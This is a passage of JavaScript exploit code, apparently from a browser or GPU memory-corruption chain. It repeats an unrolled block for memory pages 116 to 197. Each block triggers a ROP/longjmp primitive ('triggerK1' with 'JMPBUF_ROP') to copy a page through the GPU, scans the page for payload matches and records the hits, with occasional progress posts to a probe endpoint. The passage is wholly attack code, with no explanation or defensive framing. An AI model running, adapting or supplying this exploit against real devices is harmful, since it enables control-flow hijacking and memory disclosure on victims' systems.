      p12_setup_gpu_copy(p12fdPageVa(116), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[116] = ss;
      if (ss.pays > 0) p12fdPayPages.push(116);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(117), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[117] = ss;
      if (ss.pays > 0) p12fdPayPages.push(117);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(118), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[118] = ss;
      if (ss.pays > 0) p12fdPayPages.push(118);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(119), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[119] = ss;
      if (ss.pays > 0) p12fdPayPages.push(119);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(120), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[120] = ss;
      if (ss.pays > 0) p12fdPayPages.push(120);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(121), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[121] = ss;
      if (ss.pays > 0) p12fdPayPages.push(121);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(122), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[122] = ss;
      if (ss.pays > 0) p12fdPayPages.push(122);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(123), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[123] = ss;
      if (ss.pays > 0) p12fdPayPages.push(123);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(124), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[124] = ss;
      if (ss.pays > 0) p12fdPayPages.push(124);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(125), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[125] = ss;
      if (ss.pays > 0) p12fdPayPages.push(125);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(126), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[126] = ss;
      if (ss.pays > 0) p12fdPayPages.push(126);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(127), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[127] = ss;
      if (ss.pays > 0) p12fdPayPages.push(127);
      probePost('p12fd-scan-progress', 'p=127|payPages=' + p12fdPayPages.length);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(128), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[128] = ss;
      if (ss.pays > 0) p12fdPayPages.push(128);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(129), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[129] = ss;
      if (ss.pays > 0) p12fdPayPages.push(129);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(130), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[130] = ss;
      if (ss.pays > 0) p12fdPayPages.push(130);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(131), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[131] = ss;
      if (ss.pays > 0) p12fdPayPages.push(131);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(132), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[132] = ss;
      if (ss.pays > 0) p12fdPayPages.push(132);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(133), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[133] = ss;
      if (ss.pays > 0) p12fdPayPages.push(133);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(134), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[134] = ss;
      if (ss.pays > 0) p12fdPayPages.push(134);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(135), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[135] = ss;
      if (ss.pays > 0) p12fdPayPages.push(135);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(136), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[136] = ss;
      if (ss.pays > 0) p12fdPayPages.push(136);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(137), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[137] = ss;
      if (ss.pays > 0) p12fdPayPages.push(137);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(138), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[138] = ss;
      if (ss.pays > 0) p12fdPayPages.push(138);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(139), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[139] = ss;
      if (ss.pays > 0) p12fdPayPages.push(139);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(140), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[140] = ss;
      if (ss.pays > 0) p12fdPayPages.push(140);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(141), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[141] = ss;
      if (ss.pays > 0) p12fdPayPages.push(141);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(142), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[142] = ss;
      if (ss.pays > 0) p12fdPayPages.push(142);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(143), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[143] = ss;
      if (ss.pays > 0) p12fdPayPages.push(143);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(144), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[144] = ss;
      if (ss.pays > 0) p12fdPayPages.push(144);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(145), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[145] = ss;
      if (ss.pays > 0) p12fdPayPages.push(145);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(146), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[146] = ss;
      if (ss.pays > 0) p12fdPayPages.push(146);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(147), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[147] = ss;
      if (ss.pays > 0) p12fdPayPages.push(147);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(148), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[148] = ss;
      if (ss.pays > 0) p12fdPayPages.push(148);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(149), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[149] = ss;
      if (ss.pays > 0) p12fdPayPages.push(149);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(150), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[150] = ss;
      if (ss.pays > 0) p12fdPayPages.push(150);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(151), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[151] = ss;
      if (ss.pays > 0) p12fdPayPages.push(151);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(152), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[152] = ss;
      if (ss.pays > 0) p12fdPayPages.push(152);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(153), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[153] = ss;
      if (ss.pays > 0) p12fdPayPages.push(153);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(154), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[154] = ss;
      if (ss.pays > 0) p12fdPayPages.push(154);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(155), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[155] = ss;
      if (ss.pays > 0) p12fdPayPages.push(155);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(156), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[156] = ss;
      if (ss.pays > 0) p12fdPayPages.push(156);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(157), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[157] = ss;
      if (ss.pays > 0) p12fdPayPages.push(157);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(158), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[158] = ss;
      if (ss.pays > 0) p12fdPayPages.push(158);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(159), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[159] = ss;
      if (ss.pays > 0) p12fdPayPages.push(159);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(160), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[160] = ss;
      if (ss.pays > 0) p12fdPayPages.push(160);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(161), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[161] = ss;
      if (ss.pays > 0) p12fdPayPages.push(161);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(162), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[162] = ss;
      if (ss.pays > 0) p12fdPayPages.push(162);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(163), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[163] = ss;
      if (ss.pays > 0) p12fdPayPages.push(163);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(164), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[164] = ss;
      if (ss.pays > 0) p12fdPayPages.push(164);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(165), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[165] = ss;
      if (ss.pays > 0) p12fdPayPages.push(165);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(166), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[166] = ss;
      if (ss.pays > 0) p12fdPayPages.push(166);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(167), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[167] = ss;
      if (ss.pays > 0) p12fdPayPages.push(167);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(168), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[168] = ss;
      if (ss.pays > 0) p12fdPayPages.push(168);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(169), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[169] = ss;
      if (ss.pays > 0) p12fdPayPages.push(169);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(170), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[170] = ss;
      if (ss.pays > 0) p12fdPayPages.push(170);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(171), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[171] = ss;
      if (ss.pays > 0) p12fdPayPages.push(171);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(172), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[172] = ss;
      if (ss.pays > 0) p12fdPayPages.push(172);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(173), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[173] = ss;
      if (ss.pays > 0) p12fdPayPages.push(173);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(174), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[174] = ss;
      if (ss.pays > 0) p12fdPayPages.push(174);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(175), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[175] = ss;
      if (ss.pays > 0) p12fdPayPages.push(175);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(176), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[176] = ss;
      if (ss.pays > 0) p12fdPayPages.push(176);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(177), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[177] = ss;
      if (ss.pays > 0) p12fdPayPages.push(177);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(178), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[178] = ss;
      if (ss.pays > 0) p12fdPayPages.push(178);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(179), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[179] = ss;
      if (ss.pays > 0) p12fdPayPages.push(179);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(180), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[180] = ss;
      if (ss.pays > 0) p12fdPayPages.push(180);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(181), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[181] = ss;
      if (ss.pays > 0) p12fdPayPages.push(181);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(182), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[182] = ss;
      if (ss.pays > 0) p12fdPayPages.push(182);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(183), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[183] = ss;
      if (ss.pays > 0) p12fdPayPages.push(183);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(184), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[184] = ss;
      if (ss.pays > 0) p12fdPayPages.push(184);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(185), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[185] = ss;
      if (ss.pays > 0) p12fdPayPages.push(185);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(186), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[186] = ss;
      if (ss.pays > 0) p12fdPayPages.push(186);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(187), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[187] = ss;
      if (ss.pays > 0) p12fdPayPages.push(187);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(188), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[188] = ss;
      if (ss.pays > 0) p12fdPayPages.push(188);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(189), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[189] = ss;
      if (ss.pays > 0) p12fdPayPages.push(189);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(190), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[190] = ss;
      if (ss.pays > 0) p12fdPayPages.push(190);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(191), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[191] = ss;
      if (ss.pays > 0) p12fdPayPages.push(191);
      probePost('p12fd-scan-progress', 'p=191|payPages=' + p12fdPayPages.length);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(192), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[192] = ss;
      if (ss.pays > 0) p12fdPayPages.push(192);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(193), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[193] = ss;
      if (ss.pays > 0) p12fdPayPages.push(193);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(194), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[194] = ss;
      if (ss.pays > 0) p12fdPayPages.push(194);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(195), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[195] = ss;
      if (ss.pays > 0) p12fdPayPages.push(195);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(196), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[196] = ss;
      if (ss.pays > 0) p12fdPayPages.push(196);
    }
    {
      p12_setup_gpu_copy(p12fdPageVa(197), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[197] = ss;
      if (ss.pays > 0) p12fdPayPages.push(197);
